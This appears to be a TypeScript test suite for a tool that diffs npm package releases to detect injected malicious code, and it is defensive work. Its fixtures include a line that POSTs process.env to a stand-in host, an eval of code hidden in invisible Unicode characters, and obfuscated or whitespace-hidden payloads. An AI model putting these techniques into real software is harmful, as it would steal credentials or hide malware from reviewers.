import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { diffEntries, diffRelease } from '../src/code-diff.js'
import { tgz } from './helpers/tar.js'
import type { FetchFn } from '../src/types.js'

const e = (filename: string, content: string) => ({ filename, content })
const SRC = Array.from({ length: 40 }, (_, i) => `export function f${i}(a, b) { return a + b + ${i} }`).join('\n')
// Shaped like the chalk/debug payload: one very long obfuscated line appended to index.js.
const PAYLOAD = 'const _0x1a2b=[' + Array.from({ length: 300 }, (_, i) => `'\\x${(i % 90 + 10).toString(16)}'`).join(',') + '];'
const ENV_EXFIL = "fetch('https://collector.invalid/x', { method: 'POST', body: JSON.stringify(process.env) })"

describe('diffEntries', () => {
  it('chalk-style: flags a long line injected into a readable file', () => {
    const r = diffEntries([e('index.js', SRC)], [e('index.js', SRC + '\n' + PAYLOAD)])
    assert.equal(r.injectedLines.length, 1)
    assert.equal(r.injectedLines[0].file, 'index.js')
  })

  it('invisible characters: flags the decoder and the line nobody can see (technique published by Aikido, harmless code)', () => {
    const code = 'console.log("harmless");'.repeat(50)
    const hidden = [...Buffer.from(code)].map(b => String.fromCodePoint(b < 16 ? 0xFE00 + b : 0xE0100 + b - 16)).join('')
    const line = 'eval(Buffer.from(s(`' + hidden + "`)).toString('utf-8'));"
    const r = diffEntries([e('index.js', SRC)], [e('index.js', SRC + '\n' + line)])
    assert.equal(r.injectedLines.length, 1)
    assert.ok(r.newFindings.some(f => f.severity === 'critical'))
  })

  it('code pushed out of sight by spaces', () => {
    const push = (code: string, n = 400) => SRC + '\nexport const z = 1' + ' '.repeat(n) + code
    const [line] = diffEntries([e('index.js', SRC)], [e('index.js', push('; require("x").run()'))]).injectedLines
    assert.equal(line.hiddenAfter, 400)
    assert.match(line.preview, /^; require/)
    // Already there before, a normal gap, or a long run of spaces inside a string: not a signal.
    assert.equal(diffEntries([e('index.js', push('; a.b()'))], [e('index.js', push('; a.c()'))]).injectedLines.length, 0)
    assert.equal(diffEntries([e('index.js', SRC)], [e('index.js', push('; a.b()', 60))]).injectedLines.length, 0)
    assert.equal(diffEntries([e('index.js', SRC)], [e('index.js', SRC + "\nparse('1" + ' '.repeat(400) + "', 'RU').to.equal(1)")]).injectedLines.length, 0)
  })

  it('flags a dangerous pattern that the previous version never had', () => {
    const r = diffEntries([e('index.js', SRC)], [e('index.js', SRC + '\n' + ENV_EXFIL)])
    assert.ok(r.newFindings.some(f => /environment/i.test(f.title)), JSON.stringify(r.newFindings.map(f => f.title)))
  })

  it('honest: the same pattern already present before is not new', () => {
    const r = diffEntries([e('lib/a.js', SRC + '\n' + ENV_EXFIL)], [e('lib/a.js', SRC + '\n' + ENV_EXFIL + '\nexport const v = 2')])
    assert.equal(r.newFindings.length, 0)
  })

  it('honest: hashed bundle names that change every release are not new behaviour', () => {
    const r = diffEntries([e('dist/chunk-a1b2.js', ENV_EXFIL)], [e('dist/chunk-c3d4.js', ENV_EXFIL)])
    assert.equal(r.newFindings.length, 0)
    assert.equal(r.injectedLines.length, 0)
  })

  it('honest: a file that was already minified is not an injection', () => {
    const r = diffEntries([e('dist/index.js', PAYLOAD + 'a')], [e('dist/index.js', PAYLOAD + 'b')])
    assert.equal(r.injectedLines.length, 0)
  })

  it('honest: *.min.js files are ignored', () => {
    const r = diffEntries([e('dist/x.min.js', 'x')], [e('dist/x.min.js', PAYLOAD)])
    assert.equal(r.injectedLines.length, 0)
  })

  it('honest: a long line of prose (a tool description) is not an injection', () => {
    const prose = "  description: '" + 'Create one test key for a customer and plan, after the person accepts the terms. '.repeat(15) + "',"
    const r = diffEntries([e('src/tools.js', SRC)], [e('src/tools.js', SRC + '\n' + prose)])
    assert.equal(r.injectedLines.length, 0)
  })

  it('honest: an embedded base64 asset is not an injection', () => {
    const asset = "export const icon = 'data:image/png;base64," + 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk'.repeat(30) + "'"
    const r = diffEntries([e('index.js', SRC)], [e('index.js', SRC + '\n' + asset)])
    assert.equal(r.injectedLines.length, 0)
  })

  it('honest: code bundled under node_modules/ is left to its own package', () => {
    const r = diffEntries([e('index.js', SRC)], [e('index.js', SRC), e('node_modules/dep/index.js', ENV_EXFIL)])
    assert.equal(r.newFindings.length, 0)
  })

  it('honest: an ordinary code change adds nothing', () => {
    const r = diffEntries([e('index.js', SRC)], [e('index.js', SRC.replace('+ 1', '+ 100'))])
    assert.deepEqual([r.newFindings.length, r.injectedLines.length], [0, 0])
  })
})

describe('diffRelease', () => {
  it('downloads both versions and reports the injection', async () => {
    const tarballs: Record<string, Buffer> = {
      '1.0.0': tgz([{ name: 'index.js', content: SRC }]),
      '1.0.1': tgz([{ name: 'index.js', content: SRC + '\n' + PAYLOAD }]),
    }
    const fetcher: FetchFn = async (input) => {
      const url = String(input)
      const tgzMatch = url.match(/-(\d+\.\d+\.\d+)\.tgz$/)
      if (tgzMatch) return new Response(tarballs[tgzMatch[1]], { status: 200 })
      const v = url.split('/').pop() as string
      return new Response(JSON.stringify({ dist: { tarball: `https://registry.npmjs.org/p/-/p-${v}.tgz`, unpackedSize: 1000 } }), { status: 200 })
    }
    const r = await diffRelease('p', '1.0.0', '1.0.1', '', [], fetcher)
    assert.equal(r.skipped, false)
    assert.equal(r.injectedLines.length, 1)
  })

  it('skips a package over the default size, and diffs it when the limit is raised', async () => {
    const tarballs: Record<string, Buffer> = {
      '1.0.0': tgz([{ name: 'index.js', content: SRC }]),
      '1.0.1': tgz([{ name: 'index.js', content: SRC + '\n' + PAYLOAD }]),
    }
    const big = 6 * 1024 * 1024
    const fetcher: FetchFn = async (input) => {
      const url = String(input)
      const m = url.match(/-(\d+\.\d+\.\d+)\.tgz$/)
      if (m) return new Response(tarballs[m[1]], { status: 200 })
      const v = url.split('/').pop() as string
      return new Response(JSON.stringify({ dist: { tarball: `https://registry.npmjs.org/p/-/p-${v}.tgz`, unpackedSize: big } }), { status: 200 })
    }
    assert.equal((await diffRelease('p', '1.0.0', '1.0.1', '', [], fetcher)).skipped, true)
    const r = await diffRelease('p', '1.0.0', '1.0.1', '', [], fetcher, { maxBytes: 64 * 1024 * 1024 })
    assert.equal(r.skipped, false)
    assert.equal(r.injectedLines.length, 1)
  })

  it('reports skipped instead of throwing when a version cannot be fetched', async () => {
    const fetcher: FetchFn = async () => new Response('nope', { status: 404 })
    const r = await diffRelease('p', '1.0.0', '1.0.1', '', [], fetcher)
    assert.equal(r.skipped, true)
  })
})
